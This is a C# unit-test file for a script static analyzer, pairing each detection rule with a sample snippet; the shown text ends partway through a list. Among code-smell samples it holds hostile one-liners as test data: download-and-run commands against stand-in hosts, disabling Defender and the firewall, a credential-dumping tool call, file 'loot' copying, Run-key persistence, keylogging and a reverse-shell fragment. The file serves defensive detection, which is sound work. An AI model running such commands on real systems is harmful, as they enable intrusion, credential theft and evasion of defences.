using ScriptDeepView.Analyzers;
using ScriptDeepView.Analyzers.Loading;
using ScriptDeepView.Core.Model;
using L = ScriptDeepView.Core.Model.ScriptLanguage;

namespace ScriptDeepView.Tests;

public class RuleTests
{
    private static readonly StaticAnalyzer Analyzer = new();

    /// <summary>Un exemple positif par règle : toute nouvelle règle doit en ajouter un.</summary>
    public static TheoryData<string, L, string> Positives => new()
    {
        { "SDV-GEN-001", L.Python, "password = \"Sup3rS3cret!\"" },
        { "SDV-GEN-002", L.Bash, "export AWS_ACCESS_KEY_ID=AKIAABCDEFGHIJKLMNOP" },
        { "SDV-GEN-003", L.Bash, "-----BEGIN RSA PRIVATE KEY-----" },
        { "SDV-GEN-004", L.JavaScript, "const t = 'ghp_" + new string('a', 36) + "';" },
        { "SDV-GEN-005", L.PowerShell, "$p = '" + new string('A', 240) + "'" },
        { "SDV-GEN-006", L.Batch, "powershell.exe -NoP -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBi" },
        { "SDV-GEN-007", L.PowerShell, "$cs = 'Server=db01;Database=app;User Id=sa;Password=Pr0d!Pass;'" },
        { "SDV-GEN-008", L.Bash, "git clone https://deploy:S3cr3tPass@git.corp.local/app.git" },
        { "SDV-GEN-009", L.JavaScript, "const t = 'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U';" },
        { "SDV-GEN-010", L.Batch, "set CS=DefaultEndpointsProtocol=https;AccountName=acct;AccountKey=" + new string('k', 86) + "==" },
        { "SDV-GEN-011", L.Bash, "sshpass -p 'Hunter2Pass' ssh admin@host" },
        { "SDV-GEN-012", L.Python, "CONFIG = {'k': 'q8Zt3vN0xL7pR2mW9sY4bF6hJ1dK5gTq'}" },
        { "SDV-GEN-013", L.Sh, "export GITHUB_TOKEN=abc123def456ghi" },
        { "SDV-PS-001", L.PowerShell, "iex $code" },
        { "SDV-PS-002", L.PowerShell, "IEX (New-Object Net.WebClient).DownloadString('http://x')" },
        { "SDV-PS-003", L.PowerShell, "Set-ExecutionPolicy Bypass -Scope Process" },
        { "SDV-PS-004", L.PowerShell, "Set-MpPreference -DisableRealtimeMonitoring $true" },
        { "SDV-PS-005", L.PowerShell, "$s = ConvertTo-SecureString 'P@ss' -AsPlainText -Force" },
        { "SDV-PS-006", L.PowerShell, "Invoke-RestMethod $u -SkipCertificateCheck" },
        { "SDV-PS-007", L.PowerShell, "if ($items -eq $null) { }" },
        { "SDV-PS-008", L.PowerShell, "try { x } catch { }" },
        { "SDV-PS-009", L.PowerShell, "$r = @()\nforeach ($i in 1..9) { $r += $i }" },
        { "SDV-PS-010", L.PowerShell, "Get-WmiObject Win32_BIOS" },
        { "SDV-PS-011", L.PowerShell, "New-Item x | Out-Null" },
        { "SDV-PS-012", L.PowerShell, "[IO.Directory]::Delete($dir.FullName, $true)" },
        { "SDV-SH-001", L.Bash, "curl -fsSL https://get.example | sudo -E bash -" },
        { "SDV-SH-002", L.Bash, "eval \"$cmd\"" },
        { "SDV-SH-003", L.Sh, "chmod -R 777 /srv" },
        { "SDV-SH-004", L.Bash, "rm -rf \"$BUILD_DIR/\"*" },
        { "SDV-SH-005", L.Bash, "cd /opt/app" },
        { "SDV-SH-006", L.Bash, string.Join('\n', Enumerable.Range(1, 12).Select(i => $"echo {i}")) },
        { "SDV-SH-007", L.Bash, "cat log.txt | grep ERROR" },
        { "SDV-SH-008", L.Bash, "now=`date`" },
        { "SDV-SH-009", L.Bash, "for f in $(ls *.txt); do echo $f; done" },
        { "SDV-SH-010", L.Bash, "echo $PASS | sudo -S apt update" },
        { "SDV-SH-011", L.Bash, "curl -k https://intranet/file" },
        { "SDV-SH-012", L.Sh, "if [ $answer = yes ]; then" },
        { "SDV-SH-013", L.Bash, "#!/bin/bash\nATTACKMODE HID STORAGE\nRUN WIN powershell -w h -File x.ps1" },
        { "SDV-PY-001", L.Python, "result = eval(user_input)" },
        { "SDV-PY-002", L.Python, "subprocess.run(cmd, shell=True)" },
        { "SDV-PY-003", L.Python, "os.system('rm ' + f)" },
        { "SDV-PY-004", L.Python, "obj = pickle.loads(blob)" },
        { "SDV-PY-005", L.Python, "cfg = yaml.load(fh)" },
        { "SDV-PY-006", L.Python, "requests.get(url, verify=False)" },
        { "SDV-PY-007", L.Python, "h = hashlib.md5(data)" },
        { "SDV-PY-008", L.Python, "try:\n    x()\nexcept:\n    pass" },
        { "SDV-PY-009", L.Python, "def add(item, bucket=[]):" },
        { "SDV-PY-010", L.Python, "if value == None:" },
        { "SDV-PY-011", L.Python, "for i in range(len(items)):" },
        { "SDV-PY-012", L.Python, "path = tempfile.mktemp()" },
        { "SDV-JS-001", L.JavaScript, "const f = new Function('a', body);" },
        { "SDV-JS-002", L.JavaScript, "exec(`ls ${dir}`, cb);" },
        { "SDV-JS-003", L.JavaScript, "el.innerHTML = userText;" },
        { "SDV-JS-004", L.TypeScript, "const agent = new https.Agent({ rejectUnauthorized: false });" },
        { "SDV-JS-005", L.JavaScript, "if (a == b) {}" },
        { "SDV-JS-006", L.JavaScript, "var x = 1;" },
        { "SDV-JS-007", L.JavaScript, "const copy = JSON.parse(JSON.stringify(obj));" },
        { "SDV-JS-008", L.JavaScript, "const txt = fs.readFileSync(p, 'utf8');" },
        { "SDV-BAT-001", L.Batch, "certutil -urlcache -split -f http://x/a.exe a.exe" },
        { "SDV-BAT-002", L.Batch, "netsh advfirewall set allprofiles state off" },
        { "SDV-BAT-003", L.Batch, "rd /s /q \"%TARGET%\\build\"" },
        { "SDV-BAT-004", L.Batch, string.Join("\r\n", Enumerable.Range(1, 12).Select(i => $"echo {i}")) },
        { "SDV-BAT-005", L.Batch, "schtasks /create /tn x /tr c:\\a.exe /sc onlogon" },
        { "SDV-BAT-006", L.Batch, "xcopy \"%USERPROFILE%\\Documents\" \"%~d0\\loot\" /s /c /q /h /r /y" },
        { "SDV-BAT-007", L.Batch, "start /b powershell.exe -nop -w hidden -c \"iwr http://x\"" },
        { "SDV-GEN-014", L.Batch, "%~d0\\tools\\lazagne.exe all > %~d0\\out.txt" },
        { "SDV-GEN-015", L.Batch, "reg delete HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU /f" },
        { "SDV-GEN-016", L.Batch, "set \"password=Sup3rS3cret!\"" },
        { "SDV-VBS-001", L.VBScript, "Execute code" },
        { "SDV-VBS-002", L.VBScript, "Set sh = CreateObject(\"WScript.Shell\")\nsh.Run \"cmd /c \" & arg" },
        { "SDV-VBS-003", L.VBScript, "On Error Resume Next" },
        { "SDV-VBS-004", L.VBScript, "Set x = CreateObject(\"MSXML2.XMLHTTP\")\nSet s = CreateObject(\"ADODB.Stream\")" },
        { "SDV-VBS-005", L.VBScript, "CreateObject(\"WScript.Shell\").Run \"cmd /c d.cmd\", 0, False" },
        { "SDV-PL-001", L.Perl, "use strict;\neval $code;" },
        { "SDV-PL-002", L.Perl, "use strict;\nsystem(\"ls $dir\");" },
        { "SDV-PL-003", L.Perl, "my $a = 1;\nmy $b = 2;\nmy $c = 3;\nmy $d = 4;\nprint $a;" },
        { "SDV-RB-001", L.Ruby, "eval(params[:code])" },
        { "SDV-RB-002", L.Ruby, "system(\"ls #{dir}\")" },
        { "SDV-PHP-001", L.Php, "<?php eval($_POST['c']);" },
        { "SDV-PHP-002", L.Php, "<?php system('ping ' . $_GET['host']);" },
        { "SDV-PHP-003", L.Php, "<?php $o = unserialize($data);" },
        { "SDV-PHP-004", L.Php, "<?php $q = \"SELECT * FROM t WHERE id=\" . $_GET['id'];" },
        { "SDV-PHP-005", L.Php, "<?php include($_GET['page']);" },
        { "SDV-LUA-001", L.Lua, "local f = loadstring(code)" },
        { "SDV-LUA-002", L.Lua, "os.execute('rm ' .. path)" },
        { "SDV-AS-001", L.AppleScript, "do shell script \"rm -rf /tmp/x\" with administrator privileges" },
        { "SDV-AS-002", L.AppleScript, "do shell script \"ls \" & folderPath" },
        { "SDV-AU3-001", L.AutoIt, "InetGet(\"http://x/a.exe\", @TempDir & \"\\a.exe\")\nRun(@TempDir & \"\\a.exe\")" },
        { "SDV-AU3-002", L.AutoIt, "Run(\"cmd /c del \" & $sFile)" },
        { "SDV-AU3-003", L.AutoIt, "Run(\"notepad.exe\", \"\", @SW_HIDE)" },
        { "SDV-AU3-004", L.AutoIt, "RegWrite(\"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\", \"x\", \"REG_SZ\", @ScriptFullPath)" },
        { "SDV-AU3-005", L.AutoIt, "DllCall(\"kernel32.dll\", \"ptr\", \"VirtualAlloc\", \"ptr\", 0)" },
        { "SDV-AU3-006", L.AutoIt, "Execute($sCode)" },
        { "SDV-AU3-007", L.AutoIt, "If _IsPressed(\"41\") Then FileWrite($h, \"a\")" },
        { "SDV-AU3-008", L.AutoIt, "BlockInput(1)" },
        { "SDV-AU3-009", L.AutoIt, string.Join("\r\n", Enumerable.Range(1, 16).Select(i => $"Local $v{i} = {i}")) },
        { "SDV-AU3-010", L.AutoIt, "While 1\n    $x = $x + 1\nWEnd" },
        { "SDV-AHK-001", L.AutoHotkey, "UrlDownloadToFile, http://x/a.exe, %A_Temp%\\a.exe\nRun, %A_Temp%\\a.exe" },
        { "SDV-AHK-002", L.AutoHotkey, "Run, cmd /c %userCmd%" },
        { "SDV-AHK-003", L.AutoHotkey, "RegWrite, REG_SZ, HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run, x, %A_ScriptFullPath%" },
        { "SDV-AHK-004", L.AutoHotkey, "p := DllCall(\"VirtualAlloc\", \"Ptr\", 0, \"UInt\", 4096)" },
        { "SDV-AHK-005", L.AutoHotkey, "ih := InputHook(\"V\")\nFileAppend, %key%, log.txt" },
        { "SDV-AHK-006", L.AutoHotkey, "#NoTrayIcon" },
        { "SDV-AHK-007", L.AutoHotkey, string.Join("\n", Enumerable.Range(1, 16).Select(i => $"v{i} := {i}")) },
        { "SDV-TCL-001", L.Tcl, "eval $script" },
        { "SDV-TCL-002", L.Tcl, "set out [exec ls $dir]" },
        { "SDV-AWK-001", L.Awk, "{ system(\"rm -f \" $2) }" },
        { "SDV-AWK-002", L.Awk, "{ print $0 | \"sh\" }" },
        { "SDV-AWK-003", L.Awk, "while (getline line < file) print line" },
        { "SDV-SED-001", L.Sed, "s/^/date /e" },
        { "SDV-SED-002", L.Sed, "/secret/w /tmp/out.txt" },
        { "SDV-GRV-001", L.Groovy, "def p = \"ls ${dir}\".execute()" },
        { "SDV-GRV-002", L.Groovy, "def r = Eval.me(userInput)" },
        { "SDV-GRV-003", L.Groovy, "def s = 'https://x.org/a.groovy'.toURL().text" },
        { "SDV-R-001", L.R, "system(paste(\"rm -rf\", path))" },
        { "SDV-R-002", L.R, "eval(parse(text = code))" },
        { "SDV-R-003", L.R, "x <- read.csv(f, header = T)" },
        { "SDV-CS-001", L.CSharp, "Process.Start(\"cmd.exe\", \"/c del \" + path);" },
        { "SDV-CS-002", L.CSharp, "var o = new BinaryFormatter().Deserialize(stream);" },
        { "SDV-CS-003", L.CSharp, "cmd.CommandText = $\"SELECT * FROM users WHERE id = {id}\";" },
        { "SDV-CS-004", L.CSharp, "handler.ServerCertificateCustomValidationCallback = (m, c, ch, e) => true;" },
        { "SDV-CS-005", L.CSharp, "var h = MD5.HashData(data);" },
        { "SDV-CS-006", L.CSharp, "var a = Assembly.Load(bytes);" },
        { "SDV-CS-007", L.CSharp, "client.DownloadFile(url, path);\nProcess.Start(path);" },
        { "SDV-CS-008", L.CSharp, "settings.DtdProcessing = DtdProcessing.Parse;" },
        { "SDV-CS-009", L.CSharp, "var token = new Random().Next().ToString();" },
        { "SDV-CS-010", L.CSharp, "try { Run(); } catch (Exception) { }" },
        { "SDV-CS-011", L.CSharp, "public async void Save() { await Write(); }" },
        { "SDV-CS-012", L.CSharp, "var s = client.GetStringAsync(url).Result;" },
        { "SDV-CS-013", L.CSharp, "catch (Exception ex) { Log(ex); throw ex; }" },
        { "SDV-CS-014", L.CSharp, "lock (this) { count++; }" },
        { "SDV-CS-015", L.CSharp, "using var client = new HttpClient();" },
        { "SDV-CS-016", L.CSharp, "if (items.Count() > 0) { }" },
        { "SDV-CS-017", L.CSharp, "GC.Collect();" },
        { "SDV-C-001", L.C, "gets(line);" },
        { "SDV-C-002", L.C, "strcpy(buf, argv[1]);" },
        { "SDV-C-003", L.C, "scanf(\"%d %s\", &n, name);" },
        { "SDV-C-004", L.C, "printf(message);" },
        { "SDV-C-005", L.C, "system(cmd);" },
        { "SDV-C-006", L.C, "char *p = tmpnam(NULL);" },
        { "SDV-C-007", L.C, "EVP_DigestInit_ex(ctx, EVP_md5(), NULL);" },
        { "SDV-C-008", L.C, "token[i] = chars[rand() % 62];" },
        { "SDV-C-009", L.C, "WriteProcessMemory(h, addr, buf, len, NULL);" },
        { "SDV-C-010", L.C, "curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 0L);" },
        { "SDV-C-011", L.C, "chmod(path, 0777);" },
        { "SDV-C-012", L.C, "connect(s, (struct sockaddr *)&a, sizeof a);\ndup2(s, 0);\nexecl(\"/bin/sh\", \"sh\", NULL);" },
        { "SDV-C-013", L.C, "if (count = 0) return;" },
        { "SDV-C-014", L.C, "buf = realloc(buf, size);" },
        { "SDV-C-015", L.C, "struct node *n = malloc(sizeof(n));" },
        { "SDV-C-016", L.C, "while (!feof(f)) { fgets(l, 80, f); }" },
        { "SDV-C-017", L.C, "if (n > 0);\n    run();" },
        { "SDV-C-018", L.C, "strncpy(dst, src, sizeof(dst));" },
        { "SDV-C-019", L.C, "int n = atoi(argv[1]);" },
        { "SDV-C-020", L.C, "for (size_t i = 0; i < strlen(s); i++) { }" },
        { "SDV-C-021", L.C, "while (1);" },
        { "SDV-CPP-001", L.Cpp, "system((\"rm -rf \" + dir).c_str());" },
        { "SDV-CPP-002", L.Cpp, "auto q = \"SELECT * FROM users WHERE id = \" + id;" },
        { "SDV-CPP-003", L.Cpp, "ctx.set_verify_mode(ssl::verify_none);" },
        { "SDV-CPP-004", L.Cpp, "const char *p = std::to_string(n).c_str();" },
        { "SDV-CPP-005", L.Cpp, "memset(this, 0, sizeof(*this));" },
        { "SDV-CPP-006", L.Cpp, "std::auto_ptr<Node> p(new Node);" },
        { "SDV-CPP-007", L.Cpp, "try { run(); } catch (...) {}" },
        { "SDV-CPP-008", L.Cpp, "catch (std::exception e) { log(e); }" },
        { "SDV-CPP-009", L.Cpp, "catch (const std::exception& e) { throw e; }" },
        { "SDV-CPP-010", L.Cpp, "for (size_t i = 0; i < v.size() - 1; ++i) {}" },
        { "SDV-CPP-011", L.Cpp, "delete node;" },
        { "SDV-CPP-012", L.Cpp, "auto p = reinterpret_cast<int*>(buf);" },
        { "SDV-CPP-013", L.Cpp, "for (auto item : items) {}" },
        { "SDV-CPP-014", L.Cpp, "void greet(const std::string name);" },
        { "SDV-CPP-015", L.Cpp, "std::cout << n << std::endl;" },
        { "SDV-RS-001", L.Rust, "let v = unsafe { *ptr };" },
        { "SDV-RS-002", L.Rust, "let x: u32 = std::mem::transmute(f);" },
        { "SDV-RS-003", L.Rust, "Command::new(\"sh\").arg(\"-c\").arg(format!(\"ls {dir}\"));" },
        { "SDV-RS-004", L.Rust, "let q = format!(\"SELECT * FROM users WHERE id = {}\", id);" },
        { "SDV-RS-005", L.Rust, "let c = Client::builder().danger_accept_invalid_certs(true).build()?;" },
        { "SDV-RS-006", L.Rust, "let h = md5::compute(data);" },
        { "SDV-RS-007", L.Rust, "static mut COUNTER: u32 = 0;" },
        { "SDV-RS-008", L.Rust, "let f = File::open(p).unwrap();" },
        { "SDV-RS-009", L.Rust, "fn save() { todo!() }" },
        { "SDV-RS-010", L.Rust, "std::fs::remove_file(p).ok();" },
        { "SDV-RS-011", L.Rust, "std::mem::forget(guard);" },
        { "SDV-RS-012", L.Rust, "async fn poll() {\n    std::thread::sleep(d);\n}" },
        { "SDV-RS-013", L.Rust, "let n = it.filter(f).collect::<Vec<_>>().len();" },
        { "SDV-RS-014", L.Rust, "fn greet(name: &String) { }" },
        { "SDV-GEN-017", L.C, "#define DB_PASSWORD \"Sup3rS3cret!\"" },
        { "SDV-BAS-001", L.Basic, "10 GOTO 50\n20 END" },
        { "SDV-BAS-002", L.Basic, "10 VPOKE 0,1\n20 VIES=3:VITESSE=2" },
        { "SDV-BAS-003", L.Basic, "10 SHELL \"DEL \"+F$" },
        { "SDV-BAS-004", L.Basic, "10 KILL \"*.*\"" },
        { "SDV-BAS-005", L.Basic, "10 BLOAD\"GAME.BIN\",R" },
        { "SDV-BAS-006", L.Basic, "10 POKE 808,225" },
        { "SDV-BAS-007", L.Basic, "10 ON ERROR GOTO 100" },
        { "SDV-BAS-008", L.Basic, "100 RESUME NEXT" },
        { "SDV-BAS-009", L.Basic, "10 READ A$,B" },
        { "SDV-BAS-010", L.Basic, "10 X=INT(RND(1)*6)" },
        { "SDV-BAS-011", L.Basic, "10 FORI=1TO1000:NEXT" },
        { "SDV-BAS-012", L.Basic, "10 IF X=.1 THEN 20" },
        { "SDV-BAS-013", L.Basic, "10 OPEN \"LOG.TXT\" FOR OUTPUT AS #1" },
        { "SDV-BAS-014", L.Basic, "10 D=SQR(X^2+Y^2)" },
        { "SDV-BAS-015", L.Basic, "10 VPOKE 0,1\n20 FOR I=1 TO 9" },
        { "SDV-PAS-001", L.Pascal, "Exec(GetEnv('COMSPEC'), '/C ' + Cmd);" },
        { "SDV-PAS-002", L.Pascal, "{$R-,S-}" },
        { "SDV-PAS-003", L.Pascal, "Intr($13, Regs);" },
        { "SDV-PAS-004", L.Pascal, "SetIntVec($09, @Hook);\nKeep(0);" },
        { "SDV-PAS-005", L.Pascal, "Query.SQL.Text := 'SELECT * FROM t WHERE n = ''' + Name + '''';" },
        { "SDV-PAS-006", L.Pascal, "{$I-} Reset(F); {$I+}" },
        { "SDV-PAS-007", L.Pascal, "if X > 0 then;" },
        { "SDV-PAS-008", L.Pascal, "try Run; except end;" },
        { "SDV-PAS-009", L.Pascal, "Rewrite(F);" },
        { "SDV-PAS-010", L.Pascal, "program Jeu;\nbegin\n  X := Random(6);\nend." },
        { "SDV-PAS-011", L.Pascal, "uses Crt, Dos;" },
        { "SDV-PAS-012", L.Pascal, "New(P);" },
        { "SDV-PAS-013", L.Pascal, "if Ok = True then Run;" },
        { "SDV-X86-001", L.AsmX86, "    push 0x68732f2f" },
        { "SDV-X86-002", L.AsmX86, "    mov eax, fs:[30h]" },
        { "SDV-X86-003", L.AsmX86, "    int 13h" },
        { "SDV-X86-004", L.AsmX86, "    mov ax, 3100h\n    int 21h" },
        { "SDV-X86-005", L.AsmX86, "masque db '*.COM',0" },
        { "SDV-X86-006", L.AsmX86, "    rep movsb" },
        { "SDV-X86-007", L.AsmX86, "    mov ds, @data" },
        { "SDV-X86-008", L.AsmX86, "    mov [di], [si]" },
        { "SDV-X86-009", L.AsmX86, "    cli\n    hlt" },
        { "SDV-X86-010", L.AsmX86, "    mov ax, 0" },
        { "SDV-X86-011", L.AsmX86, "    cmp cx, 0" },
        { "SDV-X86-012", L.AsmX86, "    call affiche\n    ret" },
        { "SDV-Z80-001", L.AsmZ80, "    di\n    halt" },
        { "SDV-Z80-002", L.AsmZ80, "    ld hl,de" },
        { "SDV-Z80-003", L.AsmZ80, "    ld (hl),(de)" },
        { "SDV-Z80-004", L.AsmZ80, "    ld a,ixh" },
        { "SDV-Z80-005", L.AsmZ80, "    out (0A8h),a" },
        { "SDV-Z80-006", L.AsmZ80, "    ld a,0" },
        { "SDV-Z80-007", L.AsmZ80, "    cp 0" },
        { "SDV-Z80-008", L.AsmZ80, "    sla a" },
        { "SDV-Z80-009", L.AsmZ80, "    call CHPUT\n    ret" },
        { "SDV-68K-001", L.Asm68000, "    move.w $10001,d0" },
        { "SDV-68K-002", L.Asm68000, "    clr.w $dff180" },
        { "SDV-68K-003", L.Asm68000, "    move.w sr,d0" },
        { "SDV-68K-004", L.Asm68000, "    jsr _LVOForbid(a6)" },
        { "SDV-68K-005", L.Asm68000, "    move.l d0,CoolCapture(a6)" },
        { "SDV-68K-006", L.Asm68000, "    move.l #5,d0" },
        { "SDV-68K-007", L.Asm68000, "    cmp.w #0,d1" },
        { "SDV-68K-008", L.Asm68000, "    mulu #8,d0" },
        { "SDV-68K-009", L.Asm68000, "    bsr.s affiche\n    rts" },
        { "SDV-LOG-001", L.Logo, "TO SPIRALE :N\nFD :N RT 90\nSPIRALE :N + 1\nEND" },
        { "SDV-LOG-002", L.Logo, "RUN READLIST" },
        { "SDV-LOG-003", L.Logo, "SHELL (SE \"rm :F)" },
        { "SDV-LOG-004", L.Logo, "MAKE :X 5" },
        { "SDV-LOG-005", L.Logo, "FOREVER [FD 1 RT 1]" },
        { "SDV-LOG-006", L.Logo, "MAKE \"L LPUT :X :L" },
    };

    [Theory]
    [MemberData(nameof(Positives))]
    public void Rule_detects_its_sample(string ruleId, L language, string code)
    {
        var findings = Analyzer.Analyze(new ScriptSource("sample", code, language));
        Assert.Contains(findings, f => f.RuleId == ruleId);
    }

    [Fact]
    public void Every_rule_has_a_positive_sample()
    {
        var covered = Positives.Select(row => (string)row.Data.Item1).ToHashSet();
        // La règle des signatures demande un fichier signé : SignatureTests.
        var missing = Analyzer.Rules.Select(r => r.Descriptor.Id).Where(id => !covered.Contains(id) && id != Core.Signatures.ScriptSignature.RuleId).ToList();
        Assert.Empty(missing);
    }

    [Theory]
    [InlineData(L.Python, "# eval(x) dans un commentaire")]
    [InlineData(L.Python, "value = ast.literal_eval(text)")]
    [InlineData(L.Python, "cfg = yaml.load(fh, Loader=yaml.SafeLoader)")]
    [InlineData(L.Python, "if value is None:")]
    [InlineData(L.PowerShell, "if ($null -eq $items) { }")]
    [InlineData(L.PowerShell, "# Invoke-Expression est interdit ici")]
    [InlineData(L.Bash, "rm -rf \"${BUILD_DIR:?}/\"")]
    [InlineData(L.Bash, "set -euo pipefail\ncd /opt/app")]
    [InlineData(L.Bash, "if [[ $answer = yes ]]; then")]
    [InlineData(L.JavaScript, "if (a === b) {}")]
    [InlineData(L.JavaScript, "el.textContent = userText;")]
    [InlineData(L.Php, "<?php $o = json_decode($data);")]
    [InlineData(L.Python, "password = \"changeme\"")]
    public void Safe_code_is_not_reported(L language, string code)
    {
        var findings = Analyzer.Analyze(new ScriptSource("sample", code, language))
            .Where(f => f.Severity > Severity.Info && f.RuleId != "SDV-JS-006")
            .ToList();
        Assert.Empty(findings);
    }

    [Theory]
    [InlineData("SDV-CS-001", L.CSharp, "Process.Start(\"notepad.exe\");")]
    [InlineData("SDV-BAS-001", L.Basic, "10 GOTO 20\n20 PRINT \"GOTO 99\":REM GOTO 98")]
    [InlineData("SDV-BAS-001", L.Basic, "10 ON ERROR GOTO 0\n20 ON X GOSUB 10,20")]
    [InlineData("SDV-BAS-001", L.Basic, "10 MERGE \"B.BAS\"\n20 GOTO 500")]
    [InlineData("SDV-BAS-002", L.Basic, "10 VPOKE 0,1\n20 SC=1:SL=2:SC$=\"A\"")]
    [InlineData("SDV-BAS-002", L.Basic, "10 SCREEN 9:SHELL\n20 VIES=3:VITESSE=2")]
    [InlineData("SDV-BAS-003", L.Basic, "10 PRINT \"SHELL A$\"")]
    [InlineData("SDV-BAS-007", L.Basic, "10 ON ERROR GOTO 100\n100 RESUME 10")]
    [InlineData("SDV-BAS-009", L.Basic, "10 READ A\n20 DATA 5")]
    [InlineData("SDV-BAS-010", L.Basic, "10 RANDOMIZE TIMER\n20 X=RND")]
    [InlineData("SDV-BAS-010", L.Basic, "10 X=RND(-TIME)\n20 X=RND(1)")]
    [InlineData("SDV-BAS-011", L.Basic, "10 FOR I=1 TO 1000:PRINT I:NEXT")]
    [InlineData("SDV-BAS-013", L.Basic, "10 OPEN \"A\" FOR OUTPUT AS #1\n20 CLOSE")]
    [InlineData("SDV-BAS-014", L.Basic, "10 D=X^2.5")]
    [InlineData("SDV-PAS-001", L.Pascal, "Exec('C:\\TOOL.EXE', '');")]
    [InlineData("SDV-PAS-006", L.Pascal, "{$I-} Reset(F); {$I+}\nif IOResult <> 0 then Halt;")]
    [InlineData("SDV-PAS-007", L.Pascal, "if A then B;")]
    [InlineData("SDV-PAS-009", L.Pascal, "Rewrite(F);\nClose(F);")]
    [InlineData("SDV-PAS-011", L.Pascal, "{$mode objfpc}\nuses Crt;")]
    [InlineData("SDV-PAS-013", L.Pascal, "Ok := X = True;")]
    [InlineData("SDV-X86-003", L.AsmX86, "    ; int 13h")]
    [InlineData("SDV-X86-006", L.AsmX86, "    cld\n    rep movsb")]
    [InlineData("SDV-X86-007", L.AsmX86, "    mov ds, ax")]
    [InlineData("SDV-X86-010", L.AsmX86, "    mov ax, 0A000h")]
    [InlineData("SDV-X86-012", L.AsmX86, "    call [bx]\n    ret")]
    [InlineData("SDV-Z80-001", L.AsmZ80, "    di\n    ei\n    halt")]
    [InlineData("SDV-Z80-002", L.AsmZ80, "    ld sp,hl")]
    [InlineData("SDV-Z80-004", L.AsmZ80, "    ld (hl),a")]
    [InlineData("SDV-Z80-006", L.AsmZ80, "    ld a,(0)")]
    [InlineData("SDV-Z80-009", L.AsmZ80, "    call nz,CHPUT\n    ret")]
    [InlineData("SDV-68K-001", L.Asm68000, "    move.w #$10001,d0")]
    [InlineData("SDV-68K-001", L.Asm68000, "    move.b $bfe001,d0")]
    [InlineData("SDV-68K-001", L.Asm68000, "    move.w $dff006,d0")]
    [InlineData("SDV-68K-006", L.Asm68000, "    move.l #500,d0")]
    [InlineData("SDV-LOG-001", L.Logo, "TO SPIRALE :N\nIF :N > 99 [STOP]\nSPIRALE :N + 1\nEND")]
    [InlineData("SDV-LOG-001", L.Logo, "POUR CARRE :N\nREPETE 4 [AV :N TD 90]\nFIN")]
    [InlineData("SDV-LOG-004", L.Logo, "MAKE \"X 5")]
    [InlineData("SDV-CS-001", L.CSharp, "psi.ArgumentList.Add(path);")]
    [InlineData("SDV-CS-002", L.CSharp, "var o = JsonSerializer.Deserialize<Config>(json);")]
    [InlineData("SDV-CS-002", L.CSharp, "TypeNameHandling = TypeNameHandling.None,")]
    [InlineData("SDV-CS-003", L.CSharp, "cmd.CommandText = \"SELECT * FROM users WHERE id = @id\";")]
    [InlineData("SDV-CS-003", L.CSharp, "db.Users.FromSqlInterpolated($\"SELECT * FROM users WHERE id = {id}\");")]
    [InlineData("SDV-CS-004", L.CSharp, "handler.ServerCertificateCustomValidationCallback = (m, c, ch, e) => e == SslPolicyErrors.None;")]
    [InlineData("SDV-CS-005", L.CSharp, "var h = SHA256.HashData(data);")]
    [InlineData("SDV-CS-006", L.CSharp, "var a = Assembly.GetExecutingAssembly();")]
    [InlineData("SDV-CS-007", L.CSharp, "Process.Start(path);")]
    [InlineData("SDV-CS-008", L.CSharp, "settings.DtdProcessing = DtdProcessing.Prohibit;")]
    [InlineData("SDV-CS-009", L.CSharp, "var token = RandomNumberGenerator.GetHexString(32);")]
    [InlineData("SDV-CS-009", L.CSharp, "var dice = new Random().Next(6);")]
    [InlineData("SDV-CS-010", L.CSharp, "catch (IOException ex) { Log(ex); }")]
    [InlineData("SDV-CS-011", L.CSharp, "private async void OnClick(object sender, RoutedEventArgs e)")]
    [InlineData("SDV-CS-011", L.CSharp, "public async Task Save()")]
    [InlineData("SDV-CS-012", L.CSharp, "var s = await client.GetStringAsync(url);")]
    [InlineData("SDV-CS-013", L.CSharp, "throw;")]
    [InlineData("SDV-CS-013", L.CSharp, "throw new InvalidOperationException(\"x\", ex);")]
    [InlineData("SDV-CS-014", L.CSharp, "lock (_sync) { count++; }")]
    [InlineData("SDV-CS-015", L.CSharp, "private static readonly HttpClient Client = new();")]
    [InlineData("SDV-CS-016", L.CSharp, "if (items.Any()) { }")]
    [InlineData("SDV-CS-016", L.CSharp, "if (items.Count > 0) { }")]
    [InlineData("SDV-CS-017", L.CSharp, "GC.SuppressFinalize(this);")]
    [InlineData("SDV-C-001", L.C, "fgets(line, sizeof line, stdin);")]
    [InlineData("SDV-C-002", L.C, "strcpy(buf, \"ok\");")]
    [InlineData("SDV-C-002", L.C, "snprintf(buf, sizeof buf, \"%s\", s);")]
    [InlineData("SDV-C-002", L.C, "sprintf(buf, \"%d\", n);")]
    [InlineData("SDV-C-002", L.C, "char *strcpy(char *dst, const char *src);")]
    [InlineData("SDV-C-003", L.C, "scanf(\"%31s\", name);")]
    [InlineData("SDV-C-003", L.C, "scanf(\"%d\", &n);")]
    [InlineData("SDV-C-004", L.C, "printf(\"%s\", message);")]
    [InlineData("SDV-C-004", L.C, "printf(USAGE);")]
    [InlineData("SDV-C-004", L.C, "fprintf(stderr, \"x\");")]
    [InlineData("SDV-C-005", L.C, "#define run(c) popen(c, \"r\")")]
    [InlineData("SDV-C-005", L.C, "int os; /* operating system (gzip) */")]
    [InlineData("SDV-C-005", L.C, "system(\"clear\");")]
    [InlineData("SDV-C-005", L.C, "int system(const char *command);")]
    [InlineData("SDV-C-005", L.C, "system(NULL);")]
    [InlineData("SDV-C-006", L.C, "int fd = mkstemp(path);")]
    [InlineData("SDV-C-007", L.C, "case CALG_MD5:")]
    [InlineData("SDV-C-007", L.C, "static void SHA1(Bench& bench)")]
    [InlineData("SDV-C-007", L.C, "EVP_DigestInit_ex(ctx, EVP_sha256(), NULL);")]
    [InlineData("SDV-C-008", L.C, "x = rand() % 6;")]
    [InlineData("SDV-C-009", L.C, "memcpy(dst, src, len);")]
    [InlineData("SDV-C-010", L.C, "curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 1L);")]
    [InlineData("SDV-C-011", L.C, "chmod(path, 0644);")]
    [InlineData("SDV-C-011", L.C, "umask(077);")]
